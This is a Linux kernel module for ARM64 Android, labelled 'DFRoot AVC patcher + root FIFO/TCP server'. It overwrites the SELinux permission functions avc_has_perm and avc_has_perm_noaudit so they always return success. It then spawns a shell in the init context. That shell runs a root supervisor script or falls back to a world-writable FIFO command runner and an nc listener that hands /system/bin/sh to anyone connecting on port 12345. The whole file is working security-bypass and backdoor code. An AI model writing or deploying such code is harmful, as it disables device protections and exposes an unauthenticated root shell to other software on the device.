#include <linux/module.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/kmod.h>

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
typedef void *(*umh_setup_t)(const char *path, char **argv, char **envp, gfp_t gfp,
                             void *init, void *cleanup, void *data);
typedef int (*umh_exec_t)(void *info, int wait);
typedef int (*insn_patch_t)(void *addrs[], u32 insns[], int cnt);

static insn_patch_t insn_patch_text;

static __nocfi void patch_ret0(void *fn)
{
    void *addrs[3];
    u32 insns[3];

    addrs[0] = fn;
    addrs[1] = (u8 *)fn + 4;
    addrs[2] = (u8 *)fn + 8;
    insns[0] = 0xD503245F;
    insns[1] = 0xD2800000;
    insns[2] = 0xD65F03C0;
    if (insn_patch_text(addrs, insns, 3))
        pr_warn("patcher3: patch failed at %px\n", fn);
}

static int __init patcher3_init(void)
{
    struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
    kallsyms_lookup_name_t lookup;
    umh_setup_t setup;
    umh_exec_t exec;
    void *info;
    void *avc, *avc_noaudit;
    static const char sh[] = "/system/bin/sh";
    /*
     * Start the root supervisor instead of a bare nc:
     *  - the script lives in the app's private dir (versioned with the APK),
     *  - /data/local/tmp is the fallback copy pushed by the app's shim step,
     *  - the inline fallback is the old FIFO + nc pair so root still exists
     *    (degraded: one zombie per connection) if the script is missing.
     */
    static char *argv[] = { (char *)sh, "-c",
        "touch /dev/dfm0 /dev/dfm6 /dev/dfroot_root_proof; chmod 644 /dev/dfroot_root_proof; "
        "echo -n 'u:r:init:s0' > /proc/self/attr/exec; "
        "exec /system/bin/sh -c '"
        "D=/data/user/0/com.ghost.df/files/dfrootd.sh; "
        "[ -f \"$D\" ] || D=/data/local/tmp/dfrootd.sh; "
        "if [ -f \"$D\" ]; then exec /system/bin/sh \"$D\" guardian; fi; "
        "trap \"\" CHLD; "
        "rm -f /dev/dfroot_cmd; mkfifo /dev/dfroot_cmd; chmod 666 /dev/dfroot_cmd; "
        "(while true; do if read -r c < /dev/dfroot_cmd; then "
        "sh -c \"$c\" > /dev/dfroot_out 2>&1; echo __DONE__ >> /dev/dfroot_out; "
        "chmod 666 /dev/dfroot_out; fi; done) & "
        "/vendor/bin/toybox_vendor nc -s 127.0.0.1 -p 12345 -L /system/bin/sh "
        ">/dev/dfroot_out2 2>&1 &'", NULL };
    static char *envp[] = { "PATH=/system/bin", NULL };

    if (register_kprobe(&kp) < 0)
        return -EINVAL;
    lookup = (kallsyms_lookup_name_t)kp.addr;
    unregister_kprobe(&kp);

    insn_patch_text = (insn_patch_t)lookup("aarch64_insn_patch_text");
    if (!insn_patch_text)
        return -EINVAL;
    avc = (void *)lookup("avc_has_perm");
    avc_noaudit = (void *)lookup("avc_has_perm_noaudit");
    if (avc)
        patch_ret0(avc);
    if (avc_noaudit)
        patch_ret0(avc_noaudit);

    setup = (umh_setup_t)lookup("call_usermodehelper_setup");
    exec = (umh_exec_t)lookup("call_usermodehelper_exec");
    if (!setup || !exec)
        return 0;
    info = setup(sh, argv, envp, GFP_KERNEL, NULL, NULL, NULL);
    if (info) {
        ((struct subprocess_info *)info)->path = sh;
        exec(info, UMH_WAIT_EXEC);
    }
    return 0;
}

static void __exit patcher3_exit(void)
{
}

module_init(patcher3_init);
module_exit(patcher3_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("DFRoot AVC patcher + root FIFO/TCP server");
